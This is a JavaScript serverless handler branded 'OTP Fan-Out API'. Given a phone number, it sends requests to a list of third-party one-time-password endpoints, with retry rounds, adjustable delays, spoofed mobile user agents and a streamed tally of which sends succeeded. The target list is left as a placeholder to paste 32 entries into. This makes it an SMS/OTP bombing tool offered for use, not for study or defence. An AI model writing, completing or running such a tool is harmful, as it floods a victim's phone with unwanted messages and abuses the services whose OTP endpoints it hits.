const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const URLENC = { "Content-Type": "application/x-www-form-urlencoded" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [
    // ... paste all your 32 a(...) entries here exactly as they are ...
  ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

async function call(cfg) {
  const t0 = Date.now();
  const opts = { method: cfg.method || "GET", headers: cfg.headers || {}, signal: AbortSignal.timeout(T) };
  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") opts.body = cfg.body;
  const r = await fetch(cfg.url, opts);
  const ms = Date.now() - t0;
  await r.text();
  if (!r.ok) {
    const e = new Error(`HTTP ${r.status}`);
    e.httpStatus = r.status;
    e.durationMs = ms;
    throw e;
  }
  return { httpStatus: r.status, durationMs: ms };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ---- API info page (for /api or /) ----
function infoPage(endpoints) {
  const rows = endpoints.map(e => {
    const sample = e.url.replace(/\$\{n\}/g, "9999999999").replace(/9585236478|9523654123|9523694523/g, "9999999999");
    return `<tr>
      <td>${escapeHtml(e.name)}</td>
      <td>${escapeHtml(e.type)}</td>
      <td>${escapeHtml(e.method)}</td>
      <td><code>${escapeHtml(sample)}</code></td>
    </tr>`;
  }).join("");

  return `<!DOCTYPE html>
<html><head><meta charset="UTF-8"><title>OTP Fan-Out API</title>
<style>
  body { font-family: system-ui, sans-serif; background:#0f1115; color:#e6e6e6; padding:2rem; }
  h1 { font-size:1.5rem; margin-bottom:0.5rem; }
  p { color:#888; margin-bottom:1.5rem; font-size:0.9rem; }
  code { background:#1a1d24; padding:0.15rem 0.4rem; border-radius:4px; font-size:0.85rem; color:#a5d6ff; }
  table { width:100%; border-collapse:collapse; font-size:0.85rem; }
  th, td { text-align:left; padding:0.5rem 0.7rem; border-bottom:1px solid #2a2e38; }
  th { color:#888; font-weight:600; text-transform:uppercase; font-size:0.75rem; letter-spacing:0.5px; }
  td code { word-break:break-all; }
  .example { background:#1a1d24; border:1px solid #2a2e38; border-radius:8px; padding:1rem; margin-bottom:1.5rem; }
  .example a { color:#4a7dff; text-decoration:none; }
  .example a:hover { text-decoration:underline; }
</style></head><body>
<h1>OTP Fan-Out API</h1>
<p>${endpoints.length} endpoints wired. Hit <code>/api/test-num?num=&lt;number&gt;</code> to fire them.</p>

<div class="example">
  <strong>Example:</strong><br>
  <a href="/api/test-num?num=9999999999&delay=500&rounds=1">/api/test-num?num=9999999999&delay=500&rounds=1</a>
  <br><br>
  <strong>Params:</strong>
  <ul style="color:#888;font-size:0.85rem;margin-left:1.2rem;margin-top:0.3rem;">
    <li><code>num</code> — phone number (required)</li>
    <li><code>delay</code> — ms between requests (0–5000, default 1000)</li>
    <li><code>rounds</code> — retry rounds for failed only (1–10, default 1)</li>
  </ul>
</div>

<table>
<thead><tr><th>API</th><th>Type</th><th>Method</th><th>Example URL</th></tr></thead>
<tbody>${rows}</tbody>
</table>
</body></html>`;
}

function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, c => ({ "&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;" }[c]));
}

export const onRequest = async ({ request }) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  const url = new URL(request.url);
  const path = url.pathname.replace(/\/+$/, "") || "/";

  // ---- Info page on / or /api ----
  if (path === "/" || path === "/api") {
    const sampleNum = (url.searchParams.get("num") || "9999999999").trim();
    const apis = targets(sampleNum);
    return new Response(infoPage(apis), {
      headers: { "Content-Type": "text/html; charset=utf-8", ...CORS },
    });
  }

  // ---- Fire endpoint ----
  if (path !== "/api/test-num" && path !== "/test-num") {
    return new Response("Not Found", { status: 404, headers: CORS });
  }

  const raw = (url.searchParams.get("num") || url.searchParams.get("phone") || "").trim();
  if (!raw) return new Response("Missing ?num=<number>", { status: 400, headers: CORS });
  const num = raw.replace(/[\s()-]/g, "");
  if (!/^\+?\d{7,15}$/.test(num)) return new Response("Invalid phone number", { status: 400, headers: CORS });

  // delay: 0–5000 ms, default 1000
  let delay = parseInt(url.searchParams.get("delay") || "1000", 10);
  if (!Number.isFinite(delay) || delay < 0) delay = 1000;
  if (delay > 5000) delay = 5000;

  // rounds: 1–10, default 1
  let rounds = parseInt(url.searchParams.get("rounds") || "1", 10);
  if (!Number.isFinite(rounds) || rounds < 1) rounds = 1;
  if (rounds > 10) rounds = 10;

  const allApis = targets(num);
  const encoder = new TextEncoder();
  const t0 = Date.now();

  const stream = new ReadableStream({
    async start(controller) {
      const send = (obj) => controller.enqueue(encoder.encode(`data: ${JSON.stringify(obj)}\n\n`));

      send({ event: "start", total: allApis.length, delay, rounds });

      const succeededMap = new Map();
      const failedFinal = [];
      let pending = allApis.slice();

      for (let round = 1; round <= rounds && pending.length > 0; round++) {
        send({ event: "round_start", round, total: rounds, attemptCount: pending.length });
        const stillFailing = [];

        for (let i = 0; i < pending.length; i++) {
          const cfg = pending[i];
          const { base, endpoint } = splitUrl(cfg.url);

          send({ event: "request_start", round, index: i + 1, total: pending.length, api: cfg.name, type: cfg.type });

          try {
            const res = await call(cfg);
            const entry = {
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
              httpStatus: res.httpStatus, durationMs: res.durationMs, round,
            };
            if (!succeededMap.has(cfg.name)) succeededMap.set(cfg.name, entry);
            send({ event: "result", status: "success", ...entry });
          } catch (err) {
            const isT = err?.name === "TimeoutError" || err?.name === "AbortError";
            stillFailing.push(cfg);
            send({
              event: "result", status: "failed",
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
              httpStatus: err?.httpStatus ?? null,
              error: isT ? `Timeout ${T}ms` : (err?.message || "Unknown"),
              round,
            });
          }

          const isLastOfRound = i === pending.length - 1;
          const isLastRound = round === rounds;
          if (delay > 0 && !(isLastOfRound && isLastRound)) {
            send({ event: "gap", ms: delay, round });
            await sleep(delay);
          }
        }

        pending = stillFailing;
        send({ event: "round_done", round, remaining: pending.length });
      }

      for (const cfg of pending) {
        const { base, endpoint } = splitUrl(cfg.url);
        failedFinal.push({
          api: cfg.name, type: cfg.type, method: cfg.method,
          base, endpoint, url: cfg.url,
        });
      }

      send({
        event: "done",
        summary: {
          total: allApis.length,
          fulfilled: succeededMap.size,
          rejected: failedFinal.length,
          rounds, delay,
          totalDurationMs: Date.now() - t0,
        },
        succeededApis: Array.from(succeededMap.values()),
        failedApis: failedFinal,
      });

      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};
